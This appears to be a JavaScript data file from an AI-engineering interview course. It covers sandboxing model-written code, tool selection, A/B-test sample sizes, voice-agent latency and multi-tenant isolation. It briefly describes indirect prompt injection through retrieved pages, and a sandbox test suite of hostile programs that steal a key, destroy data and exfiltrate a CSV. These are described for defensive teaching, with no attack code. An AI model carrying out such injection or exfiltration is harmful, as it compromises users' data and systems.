<li>Reporting the agent's answers without comparing against plain RAG on the same set.</li></ul>`, follow: ["How do you stop it looping? → Step and token budgets, no-progress detection (same query twice), and a forced final answer (AI Module 6, lesson 5).", "How do you evaluate a research report? → Claim-level checks: each claim has a cited source that supports it, plus coverage of the sub-questions; a validated judge for the rest.", "A retrieved page contains instructions for the agent. → That is indirect prompt injection or a planted document: treat retrieved text as data, limit what the agent can do after reading it, and screen sources (AI Module 8, lessons 2 and 11)."] },
    { q: "Design a code-execution agent that runs model-written code safely", l: "security", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · AI System Design", a: `<h4>Short answer</h4>
<p>Treat model-written code as untrusted code from the internet. Run it in a sandbox with no network, a minimal read-only filesystem plus a throwaway scratch area, no host environment variables, and separate limits for CPU time, wall-clock time, memory, processes, file size and output size. Each limit stops a different failure; a timeout alone stops only two of them.</p>
<h4>Full answer</h4>
<p><b>Measured (AI Module 6, lesson 12).</b> Nine programs a model might write, run as a plain subprocess with a 10-second timeout and inside a sandbox built without root (bubblewrap namespaces plus kernel resource limits): the plain run printed a fake API key from the project folder, destroyed the data file and sent the CSV to a local "attacker" server. In the sandbox, an infinite loop hit the 5 s CPU limit, a memory bomb stopped at about 450 MB under a 512 MB limit, a process flood stopped at 30 under a limit of 32, a 1 GB write stopped at 50 MB, the key file did not exist in the sandbox's view, the data file was read-only and the network call was refused.</p>
<p><b>Design.</b></p>
<ul><li><b>Isolation level by risk:</b> namespaces and limits for trusted internal users; gVisor, Firecracker microVMs or a hosted sandbox service for untrusted users or multi-tenant products, because a shared kernel is one bug away from the host.</li>
<li><b>Inputs and outputs:</b> mount only the files the task needs, read-only; copy results out explicitly; truncate output before it goes back to the model (10,000,000 characters became 2,000).</li>
<li><b>Network:</b> none by default; if a task needs it, an allow-list proxy, because an open network plus private data plus untrusted text is the lethal trifecta (AI Module 8, lesson 3).</li>
<li><b>Lifecycle:</b> a fresh sandbox per task or session, destroyed afterwards; no persistent credentials inside.</li>
<li><b>Host-side controls:</b> step limits, cost limits, logging of every program and result, and human approval before anything leaves the sandbox.</li></ul>
<h4>Trade-offs</h4>
<ul><li>MicroVMs isolate better and start slower; containers start fast and share the kernel.</li>
<li>Strict limits stop real jobs too; set them per task type and log every limit hit.</li></ul>
<h4>Common mistakes</h4>
<ul><li>A timeout as the only control.</li>
<li>Passing the host's environment (and its API keys) into the sandbox.</li>
<li>Allowing network access "just for pip install".</li></ul>`, follow: ["The agent needs a package that isn't installed. → Pre-build images with approved packages; never let the agent install from the internet at run time (AI Module 8, lesson 9 on supply chain).", "How do you test the sandbox? → A suite of hostile programs like the lesson's nine, run in CI against every image change.", "Which checklist do you review the design against? → The OWASP Top 10 for Agentic Applications 2026 (AI Module 8, lesson 1): unexpected code execution and tool misuse are on it."] },
    { q: "An agent with dozens of tools keeps picking the wrong one. What do you do?", l: "scenario", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · Agents", a: `<h4>Short answer</h4>
<p>Measure first: build a labelled set of requests with the right tool and arguments, and score tool choice separately from argument errors. Then reduce what the model must choose from: offer only the tools relevant to each request (by intent or by search over tool descriptions), merge thin tools that are always used together into task-shaped ones, rewrite descriptions to say when to use and when not to use each tool, and move dependent sequences into code.</p>
<h4>Full answer</h4>
<p><b>1. Diagnose with a labelled set.</b> 50–100 real requests, each with the expected tool and arguments. Classify failures: wrong tool, right tool with an invented argument, no tool call at all, right calls in the wrong order. Each has a different fix.</p>
<p><b>2. Fewer choices per request.</b> AI Module 6, lesson 2: every extra tool is another option to pick wrongly. Select a subset first: route by intent, or embed tool descriptions and offer the top 5 for the request. Measure tool-choice accuracy with all tools against the subset.</p>
<p><b>3. Task-shaped tools.</b> In Stage 3, lesson 11, wrapping 12 endpoints became 4 task tools (2,553 → 1,074 bytes of definitions), and a three-call chain for "where is my refund?" became one call. In AI Module 6, lesson 2 a small model invented a match id when it had to carry one between two thin tools.</p>
<p><b>4. Descriptions as prompts.</b> Name, one-line purpose, when not to use it, argument formats with real examples and enums for fixed values. Make error results actionable ("booking_id must look like BK-1234").</p>
<p><b>5. Code for fixed sequences.</b> If step 2 always follows step 1, plan-then-execute or a workflow in code carries the value (AI Module 6, lesson 4).</p>
<p><b>6. Then the model.</b> Only after the above, try a stronger model, and compare on the same labelled set.</p>
<h4>Trade-offs</h4>
<ul><li>Tool retrieval adds a step that can miss the right tool; measure its recall.</li>
<li>Task-shaped tools are easier to use and more to maintain.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Adding more prompt instructions without measuring.</li>
<li>One generic tool (run_sql, http_get) to "simplify": hard to validate, large blast radius.</li>
<li>Exposing every API endpoint because it is easy.</li></ul>`, follow: ["How do you retrieve tools? → Embed each tool's name, description and examples; retrieve top-k per request; evaluate recall@k of the right tool before using it.", "What about MCP servers with many tools? → Allow-list the servers a host needs, and prefer servers designed around tasks (Stage 3, lesson 11)."] },
    { q: "How do you A/B test an LLM change (a new prompt or model) on live traffic?", l: "system design", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · LLMOps (A/B testing LLM systems)", a: `<h4>Short answer</h4>
<p>Only changes that pass the offline eval go live. Then I split users, not requests, into control and treatment by hashing the user id, pick one primary metric and its decision rule before starting (for example the share of sessions resolved without a human), add guardrails that can stop the test (cost and 95th-percentile latency per request, escalations, output-check failures), and compute the sample size first. Small lifts need a lot of traffic: going from a 62% to a 65% thumbs-up rate needs about 4,000 sessions per arm, so a one-day test on 2,000 sessions usually cannot see it.</p>
<h4>Full answer</h4>
<p><b>1. Gate offline first.</b> The A/B test measures user impact; it is not where you find regressions. The change must already pass the golden set and the CI gate (AI Module 5, lesson 7).</p>
<p><b>2. Randomise by user, sticky.</b> Hash the user id with a salt per experiment, as in AI Module 7, lesson 10's canary bucketing, so each user stays in one arm for the whole conversation. Randomising per request mixes two prompts inside one chat and makes the arms depend on each other.</p>
<p><b>3. Decide the metric and the rule before you start.</b> One primary metric per session (resolved without escalation, thumbs-up rate, task completed), a minimum lift worth shipping, and guardrails with stop conditions written down ("stop if escalations rise by more than 2 points or p95 latency by more than 300 ms").</p>
<p><b>4. Compute the sample size.</b> Real output of <code>ab_test.py</code> below (plain Python, a two-proportion z-test at 5% significance and 80% power; the 0.62 and 0.65 rates are assumptions fed to a simulation, not measurements):</p>
<div class="tbl"><table><thead><tr><th>Lift to detect from 0.62</th><th>Sessions per arm</th></tr></thead><tbody>
<tr><td>+0.01</td><td>36,791</td></tr><tr><td>+0.02</td><td>9,147</td></tr><tr><td><b>+0.03</b></td><td><b>4,042</b></td></tr><tr><td>+0.05</td><td>1,437</td></tr><tr><td>+0.10</td><td>346</td></tr></tbody></table></div>
<p>Then the simulation: with a true lift of +0.03 and only 2,000 sessions (1,000 per arm), one simulated test came out A 0.642, B 0.641, difference −0.001 with a 95% interval of [−0.043, +0.041]. Over 1,000 repeats the real lift was detected in only 29.0% of tests; at 8,084 sessions, in 78.7% of 300 repeats (close to the 80% power the formula promised). An A/A test, both arms on the old prompt, flagged a "significant" difference 5.1% of the time, as a 5% threshold should. Running an A/A test first checks your bucketing and logging.</p>
<p><b>5. Run whole weeks and do not stop early.</b> Match-day traffic is not Tuesday traffic. Checking the p-value every hour and stopping at the first p &lt; 0.05 inflates false positives; fix the length in advance, or use a sequential test designed for peeking.</p>
<p><b>6. Analyse per user, then decide.</b> Report the difference with its interval, the guardrails, and segment checks you named in advance (new vs returning fans, language). Ship, roll back, or extend with a reason.</p>
<p>Where the pieces are taught: paired significance and "how many questions would settle it" offline in AI Module 5, lesson 6; sticky bucketing, online metrics and rollback in AI Module 7, lesson 10; online evaluation of sampled traffic with a judge in AI Module 5, lesson 8.</p>
<h4>Trade-offs</h4>
<ul><li><b>A/B test vs canary:</b> a canary is a safety ramp (small share, watch guardrails, roll back fast); an A/B test is a measurement with a planned size. Usually canary first, then a 50/50 test.</li>
<li><b>Interleaving</b> (for ranking and retrieval): show each user a list merged from both systems and count which system's results get clicked. It needs far fewer users, but only works for ranked lists, not for a chat answer.</li>
<li><b>Shadow traffic</b> runs the new version on copies of real requests without showing users. No user risk, but no user signal: you score the shadow answers with a measured judge.</li>
<li><b>Bandits</b> move traffic toward the winner during the test. Less traffic wasted on the loser, but a weaker estimate of how big the difference is.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Randomising per request, so one conversation mixes two prompts.</li>
<li>No sample size: "we ran it for a day and it looked better".</li>
<li>Peeking and stopping at the first significant result.</li>
<li>Ten primary metrics: one will "win" by chance.</li>
<li>Treating thumbs feedback as unbiased: few users click, and unhappy ones click more.</li></ul>`, code: [{ t: "ab_test.py (plain Python; real output in the answer)", lang: "Python", src: String.raw`import math
import random
from statistics import NormalDist

def n_per_arm(p1, p2, alpha=0.05, power=0.80):
    """Sessions needed in EACH arm to detect p1 -> p2 with a two-sided two-proportion z-test."""
    z_a = NormalDist().inv_cdf(1 - alpha / 2)
    z_b = NormalDist().inv_cdf(power)
    p_bar = (p1 + p2) / 2
    num = (z_a * math.sqrt(2 * p_bar * (1 - p_bar)) + z_b * math.sqrt(p1 * (1 - p1) + p2 * (1 - p2))) ** 2
    return math.ceil(num / (p2 - p1) ** 2)

def diff_ci(x1, n1, x2, n2, conf=0.95):
    """Difference in rates (B - A), its confidence interval, and the two-sided p-value."""
    p1, p2 = x1 / n1, x2 / n2
    se = math.sqrt(p1 * (1 - p1) / n1 + p2 * (1 - p2) / n2)
    z = NormalDist().inv_cdf(1 - (1 - conf) / 2)
    p_pool = (x1 + x2) / (n1 + n2)
    se0 = math.sqrt(p_pool * (1 - p_pool) * (1 / n1 + 1 / n2))
    pval = 2 * (1 - NormalDist().cdf(abs(p2 - p1) / se0))
    return p2 - p1, (p2 - p1 - z * se, p2 - p1 + z * se), pval

A, B = 0.62, 0.65  # assumed true thumbs-up rates for the simulation
print("per arm for +0.03:", n_per_arm(A, B))          # 4042

rng = random.Random(7)
def run(n_total):
    n = n_total // 2
    xa = sum(rng.random() < A for _ in range(n))
    xb = sum(rng.random() < B for _ in range(n))
    return diff_ci(xa, n, xb, n)

d, (lo, hi), p = run(2000)
print(f"2,000 sessions: diff {d:+.3f}, 95% CI [{lo:+.3f}, {hi:+.3f}], p = {p:.2f}")
power = sum(run(2000)[2] < 0.05 for _ in range(1000)) / 1000
print(f"share of 2,000-session tests that detect the real lift: {power:.1%}")   # 29.0% in our run
` }], follow: ["Thumbs feedback is rare. What do you measure instead? → Per-session signals every session produces: escalation to a human, the same question asked again within two minutes, task completed; plus a sampled LLM judge checked against human labels (AI Module 5, lesson 5).", "How do you get an answer with less traffic? → Test bigger changes, give the test a larger share of traffic, pick a metric with less noise, or reduce variance with pre-experiment behaviour (CUPED). For direction only, a pairwise judge on shadow traffic.", "Canary or A/B test? → Both: the canary protects users while you check guardrails at 5–10%; the A/B test then answers \"is it better, and by how much?\" with a planned size."] },
    { q: "Design a real-time voice agent and budget its latency (VAD → speech-to-text → LLM → text-to-speech)", l: "system design", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · AI System Design (voice agent)", a: `<h4>Short answer</h4>
<p>The number that matters is the gap from the moment the caller stops speaking to the first sound of the reply; people in conversation usually answer within about 200 ms, and gaps above roughly a second feel broken. In the classic pipeline (voice activity detection, streaming speech-to-text, LLM, text-to-speech) the stages must overlap, not run one after another: transcribe while the caller speaks, stream LLM tokens, and start speaking as soon as the first sentence is complete. Handle interruptions (barge-in) by stopping playback and cancelling generation. A speech-to-speech model removes two hops at the cost of control and inspectability.</p>
<h4>Full answer</h4>
<p><b>Clarify.</b> Phone or browser? Languages and accents? Which actions can the agent take (book, refund, transfer to a person)? Latency target? Phone audio is narrowband (8 kHz), which makes transcription harder than a laptop microphone.</p>
<p><b>The pipeline.</b> (1) <b>VAD</b> (voice activity detection) marks speech vs silence frame by frame. (2) <b>Endpointing</b> decides the caller has finished their turn, usually after a silence threshold, better with a model that also reads the words ("my booking number is…" is not finished). (3) <b>Streaming speech-to-text</b> sends partial transcripts while the caller talks, so the final transcript is ready almost at once. (4) <b>LLM</b> with a short prompt and streamed output. (5) <b>Text-to-speech</b> fed sentence by sentence, streaming audio back.</p>
<p><b>The latency budget</b> (sample budget, illustrative, not measured; your numbers come from per-stage timestamps in traces):</p>
<div class="tbl"><table><thead><tr><th>Stage</th><th>Wait for the whole answer</th><th>Stream and chunk by sentence</th></tr></thead><tbody>
<tr><td>Endpointing silence</td><td>400 ms</td><td>400 ms</td></tr>
<tr><td>Final transcript after end of speech</td><td>150 ms</td><td>150 ms</td></tr>
<tr><td>LLM time to first token</td><td>400 ms</td><td>400 ms</td></tr>
<tr><td>LLM tokens before text-to-speech starts</td><td>60 tokens at 50/s = 1,200 ms</td><td>first sentence, 8 tokens = 160 ms</td></tr>
<tr><td>Text-to-speech time to first audio</td><td>150 ms</td><td>150 ms</td></tr>
<tr><td>Network and telephony</td><td>100 ms</td><td>100 ms</td></tr>
<tr><td><b>End of speech → first audio</b></td><td><b>2,400 ms</b></td><td><b>1,360 ms</b></td></tr></tbody></table></div>
<p>Chunking by sentence removes the largest item. What is left is endpointing and time to first token, so the next levers are: a shorter silence threshold with a turn-detection model, a short prompt with a cached static prefix (time to first token grows with prompt length, AI Module 7, lesson 5), a smaller or faster model for the first reply, and all services in one region.</p>
<p><b>Interruptions.</b> Keep listening during playback. When the caller speaks, stop audio within a couple of hundred milliseconds, cancel the LLM stream (the same cancel-on-disconnect logic as AI Module 2, lesson 4), and write into the conversation history only the part of the reply that was actually played. Otherwise the model believes it said things the caller never heard.</p>
<p><b>Tools.</b> A slow tool call means silence. Say a short filler ("Let me check that booking") while the call runs, set tight timeouts, and confirm irreversible actions out loud.</p>
<p><b>Speech output is different.</b> Instruct short replies with no lists, markdown or URLs; normalise text for speech ("£45" → "forty-five pounds", match times, booking codes read in groups).</p>
<p><b>Evaluate and operate.</b> Per-turn latency percentiles from end of speech to first audio; word error rate of the transcription on your own recorded calls (accents, crowd noise, phone lines); task success on scripted calls; how often callers interrupt or repeat themselves. Replay a fixed set of recorded calls in CI.</p>
<p>AI Module 2, lesson 13 builds this end to end: the cascaded pipeline and a speech-to-speech model, a latency simulation, barge-in with history truncated to what was played, telephony (SIP, 8 kHz μ-law, WebRTC) and word error rate. Its sample budget splits the stages slightly differently from the table above (40 ms of network each way instead of 100 ms in total, a 500 ms silence wait instead of 400 ms, a 5-token first sentence at 80 ms instead of 8 tokens at 160 ms) and reaches the same 1,360 ms when streamed. Its one-after-another design is 3,428 ms rather than 2,400 ms, because it also waits for batch speech-to-text and for text-to-speech of the whole reply. Both are samples: what matters is which stages dominate, and your own per-stage timestamps. Related parts: streaming (AI Module 2, lesson 4), what sets time to first token (AI Module 7, lesson 5), audio as model input (AI Module 3, lesson 9), tool design (AI Module 6, lesson 2).</p>
<h4>Trade-offs</h4>
<ul><li><b>Pipeline vs speech-to-speech model</b> (for example OpenAI's Realtime API): the pipeline has text in the middle, so you can log, evaluate, filter and swap any LLM or tool; it loses tone of voice and adds hops. Speech-to-speech is faster and sounds more natural, but is harder to inspect, test and constrain.</li>
<li><b>Short vs long endpointing:</b> short feels quick but cuts off callers who pause to think; long feels slow.</li>
<li><b>Smaller model for speed</b> vs a larger one for hard turns: route, or use the small model for a first acknowledgement.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Budgeting only the LLM and ignoring endpointing and text-to-speech.</li>
<li>Waiting for the full LLM reply before speaking.</li>
<li>No barge-in handling, so history contains words never spoken.</li>
<li>Testing on clean studio audio only.</li>
<li>Reading markdown, URLs or raw numbers aloud.</li></ul>`, follow: ["How do you handle a caller interrupting? → Voice detection stays on during playback; on speech, stop audio, cancel generation, and keep only the words actually played in history.", "How do you measure it in production? → Timestamp every stage per turn (end of speech, final transcript, first token, first audio) and alert on the 95th percentile of end-of-speech to first audio.", "When would you choose speech-to-speech? → When natural turn-taking and tone matter most and the agent's actions are few and low-risk; keep the pipeline when you need audit logs, strict guardrails or a specific LLM."] },
    { q: "Answers take 1.5 s; the customer wants 100 ms. What do you do?", l: "scenario", src: "AICodex · FDE interview questions", a: `<h4>Short answer</h4>
<p>First find out what has to happen in 100 ms: the full answer, the first visible response, or a decision such as a route or a label. Then do the arithmetic out loud: generating text per request cannot fit in 100 ms, so tuning the prompt will not get there. Change the design instead: serve precomputed or cached answers, replace generation with a classifier or retrieval where the task allows it, stream so the user sees something at once, or move the LLM off the critical path. Offer those as options with their quality cost and let the customer choose.</p>
<h4>Full answer</h4>
<p><b>1. Clarify the number.</b> 100 ms for what (full answer, first token, the UI reacting), at which percentile, measured where (the user's browser or your server)? Often the real need is an autocomplete, a routing decision or a check inside a payment flow: tasks that are not open-ended writing.</p>
<p><b>2. Show why generation cannot meet it.</b> Latency is time to first token plus output tokens divided by decode speed (AI Module 7, lesson 5). There, a 0.5B model on a laptop CPU took 341 ms to its first token with a 43-token prompt and decoded 8.3 tokens a second. Faster hardware shrinks both, but a 30-token answer at an illustrative 100 tokens a second is still 300 ms of decoding alone, before the network and the prompt. So the 1.5 s will not become 100 ms by trimming the prompt.</p>
<p><b>3. Pick the design by what the task is.</b></p>
<div class="tbl"><table><thead><tr><th>If the task is…</th><th>Do this</th><th>What it costs</th></tr></thead><tbody>
<tr><td>Repeated questions</td><td>Precompute answers offline (a batch job) and serve them from an exact cache keyed by normalised text; in AI Module 7, lesson 1 the exact-cache lookup took 0.1 ms and embedding plus semantic lookup 15.5 ms on a laptop CPU</td><td>Only covers known questions; answers go stale (AI Module 7, lesson 4)</td></tr>
<tr><td>A fixed set of labels (route, intent, yes/no)</td><td>A small classifier or nearest-neighbour vote over embeddings, no generation: AI Module 4, lesson 18 routed 22 of 27 questions with MiniLM and no LLM call</td><td>Needs labelled data; lower accuracy on rare cases</td></tr>
<tr><td>Needs generation, but people need to see a response</td><td>Stream and show the first token or a placeholder; then the target is time to first token: shorter prompt, prompt caching, a smaller model, servers in the same region</td><td>The full answer still takes over a second</td></tr>
<tr><td>Not needed before the user moves on</td><td>Run it asynchronously and fill the result in later or notify</td><td>More moving parts, not a chat experience</td></tr></tbody></table></div>
<p><b>4. Agree it and measure it.</b> Bring two or three options with their latency and their quality on the eval set, let the customer choose, write the target as a p95 measured at the client, and keep a large model behind the fast path for the cases it cannot handle (AI Module 1, lesson 8 on choosing models by job).</p>
<h4>Trade-offs</h4>
<ul><li>Caching and classifiers are fast and cheap but only cover what you anticipated; generation covers anything, slowly.</li>
<li>Streaming improves how fast it feels, not how fast it finishes.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Promising 100 ms and then trying prompt tweaks.</li>
<li>Quoting server time when the customer measures in the browser.</li>
<li>Treating a latency target as a model problem instead of a design problem.</li></ul>`, follow: ["Speculative decoding? → It speeds up decoding when the drafter's guesses are accepted (question 27), useful but nowhere near a 15× cut; it does nothing for the network or time to first token.", "The customer insists on generated answers at 100 ms. → Show the arithmetic and the measured numbers, and ask which part of the experience the 100 ms protects; usually it is the first visible response, which streaming or a cached opener can meet."] },
    { q: "Design a multi-tenant chatbot platform where each business gets its own bot", l: "system design", src: "amitshekhariitbhu/ai-engineering-interview-questions (GitHub, 2025–2026) · AI System Design (multi-tenant chatbot platform)", a: `<h4>Short answer</h4>
<p>One shared platform, with each tenant's bot described as versioned configuration (prompt, model, tools, documents, guardrails) rather than code. The hard part is isolation: the tenant id comes from authentication, never from the request, and every store that holds tenant data (search index, cache, memory, logs, fine-tuned adapters) is separated or filtered by it. Add per-tenant keys, quotas and cost metering at the gateway, limits so one tenant cannot slow the others, and per-tenant evals and rollouts.</p>
<h4>Full answer</h4>
<p><b>1. Clarify.</b> How many tenants, and how uneven (ten large, thousands small)? How sensitive is their data, and do any need their own region? May tenants bring their own model keys or tools? Who writes the prompts: us or them?</p>
<p><b>2. Tenant configuration as data.</b> A versioned record per tenant: prompt version, model, sampling settings, allowed tools, index id, guardrail settings, languages, branding. A change to it is a deploy: it goes through that tenant's eval and a canary like any prompt change (AI Module 7, lesson 10; question 24).</p>
<p><b>3. Isolation at every store.</b></p>
<ul><li><b>Documents:</b> an index per tenant is the strongest isolation; one shared index with a mandatory tenant filter is cheaper, but every query then depends on the filter being right (AI Module 4, lesson 11). The search uses the end user's identity too, not only the tenant's (AI Module 8, lesson 8).</li>
<li><b>Caches:</b> the key includes the tenant, language and document version, as in question 8's cache scope.</li>
<li><b>Memory and examples:</b> per user and per tenant; never put one tenant's conversations into another's few-shot examples (AI Module 8, lesson 4).</li>
<li><b>Tools:</b> each tool call runs with that tenant's credentials and least privilege.</li>
<li><b>Fine-tunes:</b> one small LoRA adapter per tenant on a shared base model, served together with multi-LoRA (AI Module 9, lesson 12).</li>
<li><b>Logs and traces:</b> tagged with the tenant and readable only by people allowed to see that tenant's data.</li></ul>
<p><b>4. The gateway.</b> Per-tenant keys, rate and token quotas, budget caps and cost per tenant per day (AI Module 7, lessons 2 and 3), which is also what billing needs.</p>
<p><b>5. Noisy neighbours.</b> Per-tenant concurrency caps and a fair queue, and separate cells for the largest or most sensitive tenants (Core 4, lesson 14).</p>
<p><b>6. Quality and operations.</b> A platform-wide golden set plus a small set per tenant; per-tenant dashboards and SLOs, because a small tenant's outage disappears in global averages (iq-3, question 34 shows it on a generated log).</p>
<h4>Trade-offs</h4>
<ul><li>Index per tenant vs shared index with filters: isolation and easy deletion vs cost and operational simplicity at thousands of tenants.</li>
<li>Letting tenants edit prompts gives flexibility and a support and safety burden; offer settings within a template first.</li>
<li>Per-tenant fine-tunes vs prompt-only customisation: better fit vs training, eval and serving work per tenant.</li></ul>
<h4>Common mistakes</h4>
<ul><li>Taking the tenant id from the request body.</li>
<li>A global answer cache or shared conversation memory.</li>
<li>One shared model quota, so one tenant's runaway agent stops everyone.</li>
<li>Testing with a single tenant only.</li></ul>`, follow: ["A tenant asks you to delete all their data. → With an index, cache namespace and log partition per tenant it is a few deletes; with shared stores you need the tenant id on every record and a tested deletion job.", "How do you price it? → Meter tokens, tool calls and storage per tenant at the gateway; you cannot price what you do not measure."] }
  ],
  examples: [
    { tag: "Interview", t: "One question, two answers: \"Reduce LLM cost by 70%\"", b: `<p><b>Weak:</b> "I'd use a cheaper model, add caching and maybe fine-tune." Three ideas, no numbers, no way to check quality.</p>
<p><b>Strong:</b> "First I'd measure where the money goes. In a request I measured, 429 input and 29 output tokens, 75% of the cost was input, so the prompt is the target. Trimming one of three retrieved chunks saves 12%. Routing 60% of traffic to a small model takes it to 60% saved, 20% exact-cache hits to 68%, and prompt caching on the static prefix to 75%. The 60% and 20% are assumptions I'd measure on our traffic, and every step has to hold the eval score." (The arithmetic is in question 6.)</p>
<p>The strong answer is not longer because it has more ideas. It is longer because every idea comes with a number and a check.</p>` },
    { tag: "Sports tech", t: "Debugging out loud: the \"7 days\" refund answer", b: `<p>A fan asks the Riverside FC bot how long refunds take for a cancelled match and is told "within 7 working days". The current policy says 14 days. Module 4, lesson 11 reproduced this exactly.</p>
<p>A strong candidate does not start by rewriting the prompt. They ask one question: was the right chunk in the prompt? The trace shows the top result was <code>refund-policy-2024#1</code>, dated 2024-07-01 and marked superseded. Retrieval found a real policy, just the wrong version. The fix is a metadata filter (<code>status = current</code>) applied before ranking, plus a job that marks old versions superseded on publish, plus a golden-set item so it never comes back. With the filter the same model answered "14 days".</p>
<p>The lesson for interviews: name the stage that failed, show the evidence, then fix it at that stage.</p>` },
    { tag: "Sports tech", t: "When the numbers say no: a semantic cache for match day", b: `<p>On match days most fan questions repeat (gates, bags, parking), so a semantic cache looks like free money. Module 7, lesson 4 labelled 16 real question pairs and scored them with MiniLM. The highest similarity of all, 0.95, was "Is Messi playing tonight?" against "Is Messi playing tomorrow?": serving the cached answer would be wrong.</p>
<p>Our cache in question 8, run on the same pairs, served 7 answers at a 0.8 threshold, and 5 of them were wrong. At 0.9 it served 2, one wrong. No threshold separates good hits from bad on these pairs.</p>
<p>The design that survives: an exact cache with normalised keys first, a semantic cache only for allow-listed FAQ intents with answers that are the same for everyone, keys scoped by language and document version, and a weekly human review of a sample of semantic hits.</p>` }
  ],
  checklist: [
    "Answer question 1 out loud in 45 minutes using the seven moves, and record yourself",
    "Write your one-page number sheet: tokens per word, the 429 + 29 token request and its cost, TTFT vs prompt length, KV bytes per token, vector memory, with the source of each",
    "Redo the 10M-document estimate on paper: tokens, chunks, vector GB in float32 and int8, embedding time, exact-search time",
    "Run the semantic cache code on Module 7's 16 pairs and explain why no threshold is safe",
    "Run the router at 3/3 and 2/3 votes and explain which mistake each setting makes",
    "Replay the looping agent trace through the loop guard and say which signal stops it and at what token count",
    "Replay Module 2's 20 JSON replies through the repair loop and explain why 9 wrong answers still pass",
    "Run the PII redactor's labelled sample and name the two gaps it leaves",
    "Run the SSE server tests and explain the cancel versus finish-and-resume trade-off",
    "For each of the 25 questions, say the short answer in under 30 seconds without notes"
  ],
  project: { t: "Your own answer bank, with evidence", b: `<p>Turn this module into material you own for interviews.</p>
<ul><li><b>Number sheet:</b> one page with every number from lesson 2, re-measured where you can on your own machine or API account (token counts with your provider's tokenizer, TTFT and tokens per second from a client at p95), each with its source and date.</li>
<li><b>Five recorded answers:</b> pick questions 1, 6, 10, 15 and 25. Record each answer in 45 minutes (design) or 10 minutes (the others), using the framework. Listen back and note where you guessed instead of citing a number.</li>
<li><b>One runnable repo:</b> put the eight pieces of code from this module (cache, router, loop guard, JSON repair, PII, SSE, prompt registry, LoRA) in one repository with their tests passing in CI, and a README that shows each one's real output.</li>
<li><b>One extension with a measurement:</b> for example, add an NER model to the PII redactor and report recall on names before and after, or add a slot check (dates, numbers, home/away) to the semantic cache and report false hits on a new labelled set you did not tune on.</li></ul>
<p><b>Done when</b> you can answer any of the 25 questions with a short answer in 30 seconds, a full answer with at least two sourced numbers, and one trade-off; the repo's tests pass; and your extension reports a measured before-and-after on data you did not tune on.</p>` },
  resources: [
    { t: "Anthropic: Building effective agents", n: "Why to prefer simple workflows over agents, and the agent patterns referred to in questions 10 and 11.", u: "https://www.anthropic.com/engineering/building-effective-agents" },
    { t: "Anthropic: Contextual Retrieval", n: "Adding document context to chunks before embedding, plus hybrid search and reranking; useful depth for questions 1 to 5.", u: "https://www.anthropic.com/news/contextual-retrieval" },
    { t: "Hamel Husain: Your AI Product Needs Evals", n: "A practitioner's case for evals as the centre of AI product work; background for questions 15 and 16.", u: "https://hamel.dev/blog/posts/evals/" },
    { t: "Zheng et al.: Judging LLM-as-a-Judge with MT-Bench and Chatbot Arena", n: "The paper that measured position and verbosity bias in LLM judges (question 16).", u: "https://arxiv.org/abs/2306.05685" },
    { t: "Simon Willison: The lethal trifecta for AI agents", n: "Private data + untrusted content + a way to send data out; the model behind question 17.", u: "https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/" },
    { t: "OWASP Top 10 for LLM Applications", n: "A shared vocabulary for LLM risks (prompt injection, sensitive data disclosure, improper output handling) to use in security answers.", u: "https://genai.owasp.org/llm-top-10/" },
    { t: "Microsoft Presidio", n: "An open-source PII detection and anonymisation library combining patterns and NER; the next step after question 18's regex redactor.", u: "https://microsoft.github.io/presidio/" },
    { t: "Hu et al.: LoRA: Low-Rank Adaptation of Large Language Models", n: "The original LoRA paper (question 20).", u: "https://arxiv.org/abs/2106.09685" },
    { t: "vLLM documentation", n: "Continuous batching, PagedAttention and quantized serving in practice (question 21).", u: "https://docs.vllm.ai/" },
    { t: "MDN: Using server-sent events", n: "The SSE wire format, event ids and Last-Event-ID reconnection used in question 22.", u: "https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events/Using_server-sent_events" },
    { t: "OpenTelemetry semantic conventions for generative AI", n: "Standard span and attribute names for model calls and agents (question 23).", u: "https://opentelemetry.io/docs/specs/semconv/gen-ai/" },
    { t: "amitshekhariitbhu/ai-engineering-interview-questions", n: "A widely shared 2025–2026 bank; source of questions 26, 28, 30, 31, 32, 33, 34 and 36.", u: "https://github.com/amitshekhariitbhu/ai-engineering-interview-questions" },
    { t: "Let's Data Science: 50 LLM and AI Engineer Interview Questions for 2026", n: "Production block including speculative decoding (question 27).", u: "https://letsdatascience.com/blog/50-llm-and-ai-engineer-interview-questions-for-2026" },
    { t: "Kohavi, Tang and Xu: Trustworthy Online Controlled Experiments", n: "The standard book on A/B testing: randomisation units, sample size, A/A tests, peeking and guardrail metrics (question 33).", u: "https://experimentguide.com/" },
    { t: "Stivers et al. (2009): Universals and cultural variation in turn-taking in conversation", n: "Measured gaps between conversational turns across ten languages, about 200 ms on average: the target a voice agent is judged against (question 34; AI Module 2, lesson 13 builds the agent).", u: "https://www.pnas.org/doi/10.1073/pnas.0903616106" },
    { t: "Aced: OpenAI forward deployed engineer interview guide", n: "Design prompts including an end-to-end batching system for LLM queries (question 29).", u: "https://www.aced.io/guides/openai-forward-deployed-engineer-interview" },
    { t: "AICodex: Forward deployed engineer interview questions", n: "Source of question 35: answers take 1.5 s and the customer wants 100 ms.", u: "https://www.aicodex.to/articles/forward-deployed-engineer-interview-questions" }
  ]
});
